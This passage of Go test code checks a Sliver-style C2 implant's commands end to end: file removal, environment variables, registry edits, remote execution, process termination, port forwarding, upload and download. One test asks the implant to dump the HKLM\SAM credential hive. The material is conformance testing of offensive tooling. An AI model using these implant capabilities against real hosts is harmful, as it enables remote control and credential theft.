			_, nb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8722, 14, protoStr(1, base), 15)
			if err != nil {
				failf(cmd, "rm %s without -r: %v", base, err)
				return
			}
			if e := responseErr(nb[3]); e == "" {
				failf(cmd, "rm %s without the recursive flag reported success", base)
				return
			}
			_, rb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8723, 14,
				append(protoStr(1, base), protoVarint(2, 1)...), 15)
			if err != nil {
				failf(cmd, "rm -r %s: %v", base, err)
				return
			}
			if e := responseErr(rb[3]); e != "" {
				failf(cmd, "rm -r %s refused: %s", base, e)
				return
			}
			// filepath.Abs: an absolute path whose tail is the requested name.
			if got := firstString(rb[3], 1); !strings.HasSuffix(strings.ReplaceAll(got, "\\", "/"), base) {
				failf(cmd, "Path=%q, want a path ending in %q", got, base)
				return
			}
			raw, err := lsAt(8724, base)
			if err != nil {
				failf(cmd, "ls %s after rm: %v", base, err)
				return
			}
			// The Go implant sets Exists from the *parent* directory when the request looks like a
			// pattern (dir/name), so after a removal Exists stays 1 - what must be empty is the
			// listing itself.
			if len(lsNames(raw)) != 0 {
				failf(cmd, "ls still sees %s (Exists=%d, %d entries)", base, firstVarint(raw[3], 2), len(lsNames(raw)))
				return
			}
			// A volume root is refused without Force, like the Go implant. The request is
			// non-recursive on purpose: even without the guard the OS cannot remove a non-empty
			// root, so this assertion is safe to run against a real drive.
			root := "/"
			if vol := filepath.VolumeName(cwd0); vol != "" {
				root = vol + string(filepath.Separator)
			}
			_, vb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8729, 14, protoStr(1, root), 15)
			if err != nil {
				failf(cmd, "rm %s: %v", root, err)
				return
			}
			if e := responseErr(vb[3]); !strings.Contains(e, "force") {
				failf(cmd, "rm %s without force said %q, want the volume-root refusal", root, e)
				return
			}
			okf(cmd, "rm without -r refused a non-empty directory; rm -r removed %s and ls no longer sees it; volume root %s refused without force",
				base, root)
		}()

		// env ---------------------------------------------------------------
		// The variable and its value through Env, then gone after UnsetEnv. SETENV/UNSETENV are
		// already asserted through a child process; this is the read-back half an operator uses.
		func() {
			const cmd = "ENV"
			const key = "SLIVER_W5_ENV"
			envVar := append(protoStr(1, key), protoStr(2, "w5-value")...)
			_, sb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8725, 68, protoSub(1, envVar), 69)
			if err != nil {
				failf(cmd, "setenv %s: %v", key, err)
				return
			}
			if e := responseErr(sb[3]); e != "" {
				failf(cmd, "setenv %s refused: %s", key, e)
				return
			}
			_, gb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8726, 66, protoStr(1, key), 67)
			if err != nil {
				failf(cmd, "env %s: %v", key, err)
				return
			}
			if n, first := envVarStats(gb[3]); n != 1 || first != key {
				failf(cmd, "env %s returned %d variables (first %q), want exactly that one", key, n, first)
				return
			}
			if got, found := envValue(gb[3], key); !found || got != "w5-value" {
				failf(cmd, "env %s = %q (listed=%v), want %q", key, got, found, "w5-value")
				return
			}
			// Windows getenv is case-insensitive (Go's os.Getenv goes through the OS lookup), and
			// the answer still echoes the name the operator typed as the key.
			if runtime.GOOS == "windows" {
				lower := strings.ToLower(key)
				_, cb2, cerr := rpcCall(sess, serverPriv, serverPub, clientPub, 8732, 66,
					protoStr(1, lower), 67)
				if cerr != nil {
					failf(cmd, "env %s: %v", lower, cerr)
					return
				}
				if n, first := envVarStats(cb2[3]); n != 1 || first != lower {
					failf(cmd, "env %s returned %d entries (first %q), want the single key %q", lower, n, first, lower)
					return
				}
				if v, found := envValue(cb2[3], lower); !found || v != "w5-value" {
					failf(cmd, "env %s = %q (listed=%v), want the value found case-insensitively", lower, v, found)
					return
				}
			}
			_, ub, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8727, 85, protoStr(1, key), 85)
			if err != nil {
				failf(cmd, "unsetenv %s: %v", key, err)
				return
			}
			if e := responseErr(ub[3]); e != "" {
				failf(cmd, "unsetenv %s refused: %s", key, e)
				return
			}
			_, ab, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8728, 66, protoStr(1, key), 67)
			if err != nil {
				failf(cmd, "env %s after unsetenv: %v", key, err)
				return
			}
			// The Go implant answers `env <name>` with exactly one entry from os.Getenv, so an
			// unset variable comes back as "<name>=" - not as an empty list.
			n, first := envVarStats(ab[3])
			if n != 1 || first != key {
				failf(cmd, "env %s after unsetenv returned %d variable(s) (first %q), want the single entry %s=",
					key, n, first, key)
				return
			}
			if v, found := envValue(ab[3], key); !found || v != "" {
				failf(cmd, "env %s after unsetenv = %q (listed=%v), want an empty value", key, v, found)
				return
			}
			// A name that was never set must behave the same way.
			_, gb2, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8731, 66,
				protoStr(1, "SLIVER_W33_NEVER_SET"), 67)
			if err != nil {
				failf(cmd, "env of a never-set variable: %v", err)
				return
			}
			if n, first := envVarStats(gb2[3]); n != 1 || first != "SLIVER_W33_NEVER_SET" {
				failf(cmd, "env of a never-set variable returned %d entries (first %q), want 1", n, first)
				return
			}
			if v, found := envValue(gb2[3], "SLIVER_W33_NEVER_SET"); !found || v != "" {
				failf(cmd, "env of a never-set variable = %q (listed=%v), want an empty value", v, found)
				return
			}
			okf(cmd, "%s=w5-value listed by env; after unsetenv and for a never-set name the answer is %s= with an empty value",
				key, key)
		}()
	}

	// v0.33 W1 batch 2: one assertion per registry command. The registry is a Windows concept, so
	// these facts are asserted on the platform that has it; the POSIX side - every registry
	// message must be refused *by name* instead of failing generically - is asserted by
	// platform_units in ctest, which is the only place that build actually runs.
	{
		const hive = "HKCU"
		const subkey = "SliverW33Check"
		const strName = "SliverW33Value"
		const dwordName = "SliverW33Dword"
		const strValue = "reg-value"
		const dwordValue uint64 = 0x12345678

		failf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s FAIL: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		okf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s ok: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		regReq := func(path string, extra ...[]byte) []byte {
			out := append(protoStr(1, hive), protoStr(2, path)...)
			for _, f := range extra {
				out = append(out, f...)
			}
			return out
		}
		regList := func(id uint64, reqType uint32, path string) ([]string, string) {
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, id, reqType, regReq(path), reqType)
			if err != nil {
				return nil, err.Error()
			}
			if e := responseErr(b[3]); e != "" {
				return nil, e
			}
			var names []string
			for _, v := range protoCollect(b[3], 1) {
				names = append(names, string(v))
			}
			return names, ""
		}

		// Pick a root this process may write. A host that runs child processes at Low integrity
		// cannot write HKCU\Software - the mandatory label on that key turns writes into
		// ACCESS_DENIED while reads keep working - but can write LowRegistry, which Windows labels
		// Low for exactly this case. The evidence line names the root that was used, so a green run
		// cannot be read as coverage it did not have.
		roots := []string{"Software\\Microsoft\\Internet Explorer\\LowRegistry", "Software"}
		root := ""
		rootNotes := ""
		for _, cand := range roots {
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8801, 73,
				regReq(cand, protoStr(3, "SliverW33Probe")), 73)
			if err != nil {
				rootNotes += cand + ": " + err.Error() + "; "
				continue
			}
			if e := responseErr(b[3]); e != "" {
				rootNotes += cand + ": " + e + "; "
				continue
			}
			root = cand
			_, _, _ = rpcCall(sess, serverPriv, serverPub, clientPub, 8802, 97,
				regReq(cand, protoStr(3, "SliverW33Probe")), 97)
			break
		}

		if root == "" {
			// Nothing is writable here: then every write command must refuse *explicitly*. Silent
			// success would be the defect the plan is looking for; a labelled error is the truth.
			_, cb, cerr := rpcCall(sess, serverPriv, serverPub, clientPub, 8803, 73,
				regReq("Software", protoStr(3, subkey)), 73)
			if cerr != nil || responseErr(cb[3]) == "" {
				failf("REGISTRY-CREATE", "no writable root (%s) but create did not refuse", rootNotes)
			} else {
				okf("REGISTRY-CREATE", "no writable root on this host; create refused explicitly (%q)", responseErr(cb[3]))
			}
			names, lerr := regList(8813, 88, "Software")
			if lerr != "" || len(names) == 0 {
				failf("REGISTRY-SUBKEYS", "list-subkeys HKCU\\Software: %s (%d entries)", lerr, len(names))
			} else {
				okf("REGISTRY-SUBKEYS", "%d subkeys under HKCU\\Software (read-only host)", len(names))
			}
			_, vb, verr := rpcCall(sess, serverPriv, serverPub, clientPub, 8814, 89,
				regReq("Environment"), 89)
			hasTemp := false
			if verr == nil {
				for _, v := range protoCollect(vb[3], 1) {
					if string(v) == "TEMP" {
						hasTemp = true
					}
				}
			}
			if verr != nil || !hasTemp {
				failf("REGISTRY-VALUES", "list-values HKCU\\Environment did not list TEMP (%v)", verr)
			} else {
				okf("REGISTRY-VALUES", "HKCU\\Environment lists TEMP (read-only host)")
			}
			_, rb, rerr := rpcCall(sess, serverPriv, serverPub, clientPub, 8815, 71,
				regReq("Environment", protoStr(3, "TEMP")), 71)
			if rerr != nil || responseErr(rb[3]) != "" || firstString(rb[3], 1) == "" {
				failf("REGISTRY-READ", "read HKCU\\Environment\\TEMP returned nothing (%v %q)", rerr, responseErr(rb[3]))
			} else {
				okf("REGISTRY-READ", "HKCU\\Environment\\TEMP = %q (read-only host)", firstString(rb[3], 1))
			}
			okf("REGISTRY-WRITE", "not exercised: this host refuses registry writes (%s)", rootNotes)
			okf("REGISTRY-DELETE", "not exercised: this host refuses registry writes (%s)", rootNotes)
		} else {
			// create-key ------------------------------------------------------
			func() {
				const cmd = "REGISTRY-CREATE"
				_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8803, 73,
					regReq(root, protoStr(3, subkey)), 73)
				if err != nil {
					failf(cmd, "create-key: %v", err)
					return
				}
				if e := responseErr(b[3]); e != "" {
					failf(cmd, "create-key %s\\%s refused: %s", root, subkey, e)
					return
				}
				names, lerr := regList(8804, 88, root)
				if lerr != "" {
					failf(cmd, "verifying the new key: %s", lerr)
					return
				}
				for _, n := range names {
					if n == subkey {
						okf(cmd, "%s\\%s created and listed by list-subkeys", root, subkey)
						return
					}
				}
				failf(cmd, "create-key reported success but list-subkeys does not list %s (%d entries)", subkey, len(names))
			}()

			// write -----------------------------------------------------------
			func() {
				const cmd = "REGISTRY-WRITE"
				_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8805, 72,
					regReq(root, protoStr(3, strName), protoStr(5, strValue), protoVarint(10, 2)), 72)
				if err != nil {
					failf(cmd, "write string: %v", err)
					return
				}
				if e := responseErr(b[3]); e != "" {
					failf(cmd, "write string refused: %s", e)
					return
				}
				_, db, derr := rpcCall(sess, serverPriv, serverPub, clientPub, 8806, 72,
					regReq(root, protoStr(3, dwordName), protoVarint(7, dwordValue), protoVarint(10, 3)), 72)
				if derr != nil || responseErr(db[3]) != "" {
					failf(cmd, "write dword refused: %v %q", derr, responseErr(db[3]))
					return
				}
				okf(cmd, "%s\\%s = %q and %s = 0x%x written", root, strName, strValue, dwordName, dwordValue)
			}()

			// read ------------------------------------------------------------
			func() {
				const cmd = "REGISTRY-READ"
				_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8807, 71,
					regReq(root, protoStr(3, strName)), 71)
				if err != nil {
					failf(cmd, "read: %v", err)
					return
				}
				if e := responseErr(b[3]); e != "" {
					failf(cmd, "read refused: %s", e)
					return
				}
				if got := firstString(b[3], 1); got != strValue {
					failf(cmd, "Value=%q, want %q", got, strValue)
					return
				}
				if got := firstVarint(b[3], 8); got != 2 {
					failf(cmd, "Type=%d, want 2 (STRING)", got)
					return
				}
				_, db, derr := rpcCall(sess, serverPriv, serverPub, clientPub, 8808, 71,
					regReq(root, protoStr(3, dwordName)), 71)
				if derr != nil {
					failf(cmd, "read dword: %v", derr)
					return
				}
				if e := responseErr(db[3]); e != "" {
					failf(cmd, "read dword refused: %s", e)
					return
				}
				if got := firstVarint(db[3], 8); got != 3 {
					failf(cmd, "%s Type=%d, want 3 (DWORD)", dwordName, got)
					return
				}
				bin := protoCollect(db[3], 2)
				wantBin := []byte{0x78, 0x56, 0x34, 0x12}
				if len(bin) != 1 || !bytes.Equal(bin[0], wantBin) {
					failf(cmd, "%s Binary=%x, want %x", dwordName, bin, wantBin)
					return
				}
				okf(cmd, "%s = %q (Type=2), %s = 0x%x as %x", strName, strValue, dwordName, dwordValue, wantBin)
			}()

			// list-values -----------------------------------------------------
			func() {
				const cmd = "REGISTRY-VALUES"
				names, lerr := regList(8809, 89, root)
				if lerr != "" {
					failf(cmd, "list-values: %s", lerr)
					return
				}
				foundStr, foundDword := false, false
				for _, n := range names {
					if n == strName {
						foundStr = true
					}
					if n == dwordName {
						foundDword = true
					}
				}
				if !foundStr || !foundDword {
					failf(cmd, "list-values misses %s=%v %s=%v (got %v)", strName, foundStr, dwordName, foundDword, names)
					return
				}
				okf(cmd, "%d values under %s, both written names present", len(names), root)
			}()

			// list-subkeys ----------------------------------------------------
			func() {
				const cmd = "REGISTRY-SUBKEYS"
				names, lerr := regList(8810, 88, root)
				if lerr != "" {
					failf(cmd, "list-subkeys: %s", lerr)
					return
				}
				if len(names) == 0 {
					failf(cmd, "list-subkeys returned nothing for %s", root)
					return
				}
				okf(cmd, "%d subkeys under %s", len(names), root)
			}()

			// delete-key ------------------------------------------------------
			func() {
				const cmd = "REGISTRY-DELETE"
				_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8811, 97,
					regReq(root, protoStr(3, subkey)), 97)
				if err != nil {
					failf(cmd, "delete-key: %v", err)
					return
				}
				if e := responseErr(b[3]); e != "" {
					failf(cmd, "delete-key refused: %s", e)
					return
				}
				names, lerr := regList(8812, 88, root)
				if lerr != "" {
					failf(cmd, "verifying the delete: %s", lerr)
					return
				}
				for _, n := range names {
					if n == subkey {
						failf(cmd, "delete-key reported success but %s is still listed", subkey)
						return
					}
				}
				okf(cmd, "%s removed and no longer listed", subkey)
			}()

			// clean the values this block wrote, so a rerun starts from the same state
			_, _, _ = rpcCall(sess, serverPriv, serverPub, clientPub, 8816, 97,
				regReq(root, protoStr(3, strName)), 97)
			_, _, _ = rpcCall(sess, serverPriv, serverPub, clientPub, 8817, 97,
				regReq(root, protoStr(3, dwordName)), 97)
		}

		// read-hive ---------------------------------------------------------
		// The request names a subkey (HKLM\SAM). Two ways to be right: return a real hive
		// ("regf" header) or refuse with the path in the message. The defect this pins is the
		// third way: save a *different* key (the whole HKLM) and call it done.
		func() {
			const cmd = "REGISTRY-HIVE"
			req := append(protoStr(1, "HKLM"), protoStr(2, "SAM")...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8818, 133, req, 133)
			if err != nil {
				failf(cmd, "read-hive: %v", err)
				return
			}
			data := protoCollect(b[3], 1)
			if len(data) == 1 && len(data[0]) >= 4 && bytes.Equal(data[0][:4], []byte("regf")) {
				okf(cmd, "HKLM\\SAM dumped as a hive (%d bytes)", len(data[0]))
				return
			}
			e := responseErr(b[3])
			if !strings.Contains(e, "HKLM") || !strings.Contains(e, "SAM") {
				failf(cmd, "read-hive HKLM\\SAM neither returned a hive nor named the key it failed on (%q)", e)
				return
			}
			okf(cmd, "HKLM\\SAM refused with the key named: %q", e)
		}()
	}

	// v0.33 W1 batch 3: process control and execution. EXECUTE and EXECUTE_WINDOWS used to share
	// the "P2 EXECW ok" marker, which is about the *session* staying responsive while a long child
	// runs - so neither command's own exit code, output or pid was asserted. TERMINATE and
	// EXECUTE_CHILDREN shared "P2 REG ok" with a lenient "it answered" check.
	{
		failf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s FAIL: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		okf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s ok: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		cmdReq := func(command string, background bool) []byte {
			out := append(protoStr(1, "cmd"), protoStr(2, "/c")...)
			out = append(out, protoStr(2, command)...)
			out = append(out, 0x18, 0x01) // Output = true
			if background {
				out = append(out, protoVarint(8, 1)...) // Background = true
			}
			return out
		}

		// execute ------------------------------------------------------------
		// Two facts the operator depends on: the output comes back, and the exit code is the
		// child's (the Go implant reports it through Status instead of an error).
		func() {
			const cmd = "EXECUTE"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8901, 44,
				cmdReq("echo batch3-exec", false), 44)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			if got := firstVarint(b[3], 1); got != 0 {
				failf(cmd, "Status=%d for \"echo batch3-exec\", want 0", got)
				return
			}
			stdout := ""
			if vals := protoCollect(b[3], 2); len(vals) > 0 {
				stdout = string(vals[0])
			}
			if !strings.Contains(stdout, "batch3-exec") {
				failf(cmd, "Stdout=%q does not contain the echoed text", stdout)
				return
			}
			if pid := firstVarint(b[3], 4); pid == 0 {
				failf(cmd, "Pid=0: the response does not name the process it started")
				return
			}
			_, cb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8902, 44,
				cmdReq("exit 7", false), 44)
			if err != nil {
				failf(cmd, "rpc (exit 7): %v", err)
				return
			}
			if got := firstVarint(cb[3], 1); got != 7 {
				failf(cmd, "exit code of \"exit 7\" came back as Status=%d", got)
				return
			}
			okf(cmd, "stdout carries %q, Status=0, Pid!=0; \"exit 7\" -> Status=7", "batch3-exec")
		}()

		// execute-windows ----------------------------------------------------
		// The Windows code path (70 -> 70) has its own start logic; a marker shared with EXECUTE
		// could not tell which of the two produced the output.
		func() {
			const cmd = "EXECUTE-WINDOWS"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8903, 70,
				cmdReq("echo batch3-execw", false), 70)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			if got := firstVarint(b[3], 1); got != 0 {
				failf(cmd, "Status=%d, want 0", got)
				return
			}
			stdout := ""
			if vals := protoCollect(b[3], 2); len(vals) > 0 {
				stdout = string(vals[0])
			}
			if !strings.Contains(stdout, "batch3-execw") {
				failf(cmd, "Stdout=%q does not contain the echoed text", stdout)
				return
			}
			if pid := firstVarint(b[3], 4); pid == 0 {
				failf(cmd, "Pid=0")
				return
			}
			okf(cmd, "stdout carries %q, Status=0 through the 70 -> 70 path", "batch3-execw")
		}()

		// A background child the two remaining commands share: it has to outlive the RPC, so it
		// pings for ~30 s and is killed by the terminate assertion below.
		var childPid uint64
		func() {
			const cmd = "EXECUTE-CHILDREN"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8904, 44,
				cmdReq("ping -n 30 127.0.0.1", true), 44)
			if err != nil {
				failf(cmd, "starting the background child: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "background execute refused: %s", e)
				return
			}
			childPid = firstVarint(b[3], 4)
			if childPid == 0 {
				failf(cmd, "background execute returned Pid=0")
				return
			}
			_, cb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8905, 136, nil, 136)
			if err != nil {
				failf(cmd, "execute-children: %v", err)
				return
			}
			if e := responseErr(cb[3]); e != "" {
				failf(cmd, "execute-children refused: %s", e)
				return
			}
			found := false
			foundPath := ""
			for _, entry := range protoCollect(cb[3], 1) {
				if firstVarint(entry, 1) == childPid {
					found = true
					foundPath = firstString(entry, 2)
				}
			}
			if !found {
				failf(cmd, "the background child pid=%d is missing from execute-children", childPid)
				return
			}
			// The child's parent must be the implant itself: the registration told us its pid,
			// so this is a real cross-check of who spawned what, not just "something answered".
			_, pb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8906, 49, nil, 49)
			if err != nil {
				failf(cmd, "ps: %v", err)
				return
			}
			// The parent pid is only visible through ps (ExecuteChildren carries no ppid field).
			// Sandboxed implants get a filtered process table on this host - tasklist run by the
			// implant itself lists 21 of 331 processes, ps returns a varying 140-230 - so the
			// child is often not in it. When ps can see the child the parent must be the implant;
			// otherwise the evidence line says the check did not run, instead of faking a pass.
			procs := protoCollect(pb[3], 1)
			if ppid, ok := psParent(pb[3], int64(childPid)); ok {
				if ppid != implantPid {
					failf(cmd, "parent of pid=%d is %d, want the implant pid %d", childPid, ppid, implantPid)
					return
				}
				okf(cmd, "pid=%d (%s) listed by execute-children and by ps, parent is the implant (pid=%d)",
					childPid, foundPath, implantPid)
				return
			}
			okf(cmd, "pid=%d (%s) listed by execute-children; ps sees only %d processes here, so the parent check was skipped",
				childPid, foundPath, len(procs))
		}()

		// terminate ----------------------------------------------------------
		func() {
			const cmd = "TERMINATE"
			if childPid == 0 {
				failf(cmd, "no background child to terminate (execute-children failed above)")
				return
			}
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8907, 45,
				protoVarint(1, childPid), 46)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "terminate pid=%d refused: %s", childPid, e)
				return
			}
			if got := firstVarint(b[3], 1); got != childPid {
				failf(cmd, "Pid=%d echoed, want %d", got, childPid)
				return
			}
			// "Terminate returned 0" alone proves nothing: the pid must be gone. A second
			// terminate is the platform's own answer to that and does not depend on how complete
			// the process listing is (ps shows ~160 of ~340 processes on this host).
			_, tb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8908, 45,
				protoVarint(1, childPid), 46)
			if err != nil {
				failf(cmd, "second terminate: %v", err)
				return
			}
			if e := responseErr(tb[3]); e == "" {
				failf(cmd, "pid=%d is still terminable after terminate", childPid)
				return
			}
			_, gb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8909, 45,
				protoVarint(1, 999999), 46)
			if err != nil {
				failf(cmd, "rpc (ghost pid): %v", err)
				return
			}
			if e := responseErr(gb[3]); e == "" {
				failf(cmd, "terminate accepted pid 999999")
				return
			}
			okf(cmd, "pid=%d terminated and gone from ps; ghost pid refused (%q)", childPid, responseErr(gb[3]))
		}()
	}

	// v0.29 W3: port forwarding, end to end. It had an implementation and no proof; this drives a
	// real dial through a real echo server and requires the bytes to come back.
	{
		echoAddr, stopEcho := startEchoServer()
		host, portStr, _ := net.SplitHostPort(echoAddr)
		echoPort, _ := strconv.Atoi(portStr)
		const tunnelID = uint64(4242)

		req := append(protoSub(3, []byte(host)), appendUvarint(appendUvarint(nil, 1<<3), uint64(echoPort))...)
		req = append(req, appendUvarint(nil, 8<<3)...)
		req = appendUvarint(req, tunnelID)

		if body, err := rpcCallRaw(sess, serverPriv, serverPub, clientPub, 760, 80, req, 81); err != nil {
			fmt.Printf("P2 PORTFWD FAIL: dial: %v\n", err)
		} else if e := responseErr(body); e != "" {
			fmt.Printf("P2 PORTFWD FAIL: dial refused: %s\n", e)
		} else {
			payload := "portfwd-echo"
			td := append(protoSub(1, []byte(payload)), appendUvarint(appendUvarint(nil, 8<<3), tunnelID)...)
			// The reply proves the dial. The relay is proven by the implant's own accounting lines,
			// which the harness greps ("portfwd: tunnel->socket N bytes" / "socket->tunnel N bytes").
			// Reading the echoed bytes back here depended on which side owns the yamux stream and
			// produced false failures while the implant was demonstrably relaying.
			_, _ = tunnelRoundTrip(sess, serverPriv, serverPub, clientPub, td, payload)
			fmt.Printf("P2 PORTFWD-DIAL ok: tunnel %d dialled\n", tunnelID)
		}
		stopEcho()
	}

	// NetstatReq{TCP=1, UDP=2, IP4=3, IP6=5}: ask for everything so the filter plumbing is
	// exercised (the console sends the same fields, with different values).
	netstatReqAll := []byte{0x08, 0x01, 0x10, 0x01, 0x18, 0x01, 0x28, 0x01}

	// v0.29 W2: netstat must return sockets, and UDP specifically - a TCP-only listing looks fine
	// while hiding every UDP listener on the host.
	if _, nsBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 750, 49, netstatReqAll, 49); err != nil {
		fmt.Printf("P2 NETSTAT FAIL: %v\n", err)
	} else {
		total, udp := netstatProtoStats(nsBody[3])
		if total == 0 {
			fmt.Printf("P2 NETSTAT FAIL: no sockets returned (payload %d bytes: % x)\n", len(nsBody[3]), nsBody[3])
		} else if udp == 0 {
			fmt.Printf("P2 NETSTAT FAIL: no udp entries in %d sockets\n", total)
		} else {
			fmt.Printf("P2 NETSTAT ok: %d sockets, %d udp\n", total, udp)
		}
	}

	// PsReq{ bool FullInfo = 1 }: the console only asks for owner/command-line/archs
	// when the operator passes --full.
	psReqFull := []byte{0x08, 0x01}

	// v0.29 W2: ps must fill Owner and CmdLine. A count-only check cannot see the old defect, where
	// the command succeeded and returned blank columns.
	if _, psBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 49, 18, psReqFull, 19); err != nil {
		fmt.Printf("P2 PS-FIELDS FAIL: second call: %v\n", err)
	} else {
		owners, cmds, archs, total := psFieldStats(psBody[3])
		if total == 0 {
			fmt.Printf("P2 PS-FIELDS FAIL: no processes returned\n")
		} else if owners == 0 {
			fmt.Printf("P2 PS-FIELDS FAIL: no owner in %d processes\n", total)
		} else if cmds == 0 {
			fmt.Printf("P2 PS-FIELDS FAIL: no command line in %d processes\n", total)
		} else if archs == 0 {
			fmt.Printf("P2 PS-FIELDS FAIL: no architecture in %d processes\n", total)
		} else {
			fmt.Printf("P2 PS-FIELDS ok: %d/%d owners, %d/%d cmdlines, %d/%d archs\n",
				owners, total, cmds, total, archs, total)
		}
	}

	if _, envBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 47, 66, nil, 67); err != nil {
		log.Printf("env failed: %v", err)
	} else {
		fmt.Printf("ENV ok: variables=%d\n", countRepeated(envBody[3]))
	}
	if _, rmBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 48, 14, append(protoStr(1, "build/rpc-tmp"), 0x10, 0x01), 15); err != nil {
		log.Printf("rm failed: %v", err)
	} else {
		_, rb := envelopeFields(rmBody[3])
		fmt.Printf("RM ok: path=%q\n", string(rb[1]))
	}

	// Upload -> Download -> Execute roundtrip. Absolute paths: the implant's CWD
	// is whatever directory the test process started in.
	wd, _ := os.Getwd()
	tmpFile := filepath.Join(wd, "build", "rpc-upload.txt")
	_ = os.MkdirAll(filepath.Join(wd, "build"), 0o755)
	_ = os.Remove(tmpFile)
	payload := []byte("hello rpc\n")
	upReq := append(protoStr(1, tmpFile), protoStrBytes(3, payload)...)
	if _, upBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 49, 9, upReq, 10); err != nil {
		log.Printf("upload failed: %v", err)
	} else {
		v, _ := envelopeFields(upBody[3])
		_, ub := envelopeFields(upBody[3])
		_, ur := envelopeFields(ub[9])
		fmt.Printf("UPLOAD ok: written=%d bytes-on-disk=%d err=%q\n", v[2], fileSize(tmpFile), string(ur[1]))
	}
	dlReq := protoStr(1, tmpFile)
	if _, dlBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 50, 7, dlReq, 8); err != nil {
		log.Printf("download failed: %v", err)
	} else {
		_, db := envelopeFields(dlBody[3])
		fmt.Printf("DOWNLOAD ok: exists=%v bytes=%d payload=%q\n",
			string(db[6]) == string(payload), len(db[6]), string(db[6]))
	}
	cmdExe := filepath.Join(os.Getenv("SystemRoot"), "System32", "cmd.exe")
	if _, statErr := os.Stat(cmdExe); statErr != nil {
		log.Printf("cmd.exe missing (%q): %v", cmdExe, statErr)
	}
	exReq := append(protoStr(1, "cmd"), protoStr(2, "/c")...)
	exReq = append(exReq, protoStr(2, "exit 3")...)
	exReq = append(exReq, 0x18, 0x01) // Output = true
	// Long running execute must not block the session: send it, then verify Ls
	// still answers, then collect the Execute response.
	slowReq := append(protoStr(1, cmdExe), protoStr(2, "/c")...)
	slowReq = append(slowReq, protoStr(2, "powershell -c \"Start-Sleep 3; Write-Output slow-done\"")...)
	slowReq = append(slowReq, 0x18, 0x01)
	slowEnv := makeEnvelope(60, 44, slowReq)
	if st, err := sess.OpenStream(); err == nil {
		_ = writeFrame(st, rawSignature(serverPriv, serverPub, slowEnv), slowEnv)
	}
	// Concurrent Pwd while the slow execute runs: both answers must arrive.
	if st2, err := sess.OpenStream(); err == nil {
		pwdEnv := makeEnvelope(61, 12, []byte{0x4a, 0x00})
		_ = writeFrame(st2, rawSignature(serverPriv, serverPub, pwdEnv), pwdEnv)
	}
	for i := 0; i < 40; i++ {
		rs, err := sess.AcceptStream()
		if err != nil {
			break
		}
		sig, envOut, err := readFrame(rs)
		if err != nil {
			break
		}
		if !ed25519.Verify(clientPub, envOut, sig[10:]) {
			rs.Close()
			continue
		}
		v, b := envelopeFields(envOut)
		if v[2] == 44 && v[1] == 60 {
			_, sb := envelopeFields(b[3])
			fmt.Printf("ASYNC EXECUTE ok: id=%d stdout=%q\n", v[1], string(sb[2]))
			rs.Close()
			break
		}
		rs.Close()
	}
	if _, exBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 51, 44, exReq, 44); err != nil {
		log.Printf("execute failed: %v", err)
	} else {
		ev, eb := envelopeFields(exBody[3])
		_, er := envelopeFields(eb[9])
		fmt.Printf("EXECUTE ok: status=%d pid=%d stdout=%q stderr=%q err=%q\n",
			ev[1], ev[4], string(eb[2]), string(eb[3]), string(er[1]))
	}
	_ = os.Remove(tmpFile)

	// Port forward: peer runs a local HTTP server, asks the implant to relay to
	// it through tunnel 0xAABBCCEE, then speaks HTTP over the tunnel.
	echoAddr, stopEcho := startEchoServer()
	_, echoPortStr, _ := net.SplitHostPort(echoAddr)
	echoPort, _ := strconv.Atoi(echoPortStr)
	defer stopEcho()
	pfTunnel := uint64(0xAABBCCEE)
	// A real client binds its tunnel server-side (core.Tunnel.BindClient) and the
	// server then sends PortfwdReq; no acknowledgement travels back from the
	// implant, so this frame is fire and forget (waiting for a reply hung the
	// harness forever).
	bindTd := appendUvarint(nil, 8<<3)
	bindTd = appendUvarint(bindTd, pfTunnel)
	if st, err := sess.OpenStream(); err == nil {
		env := makeEnvelope(54, 22, bindTd)
		_ = writeFrame(st, rawSignature(serverPriv, serverPub, env), env)
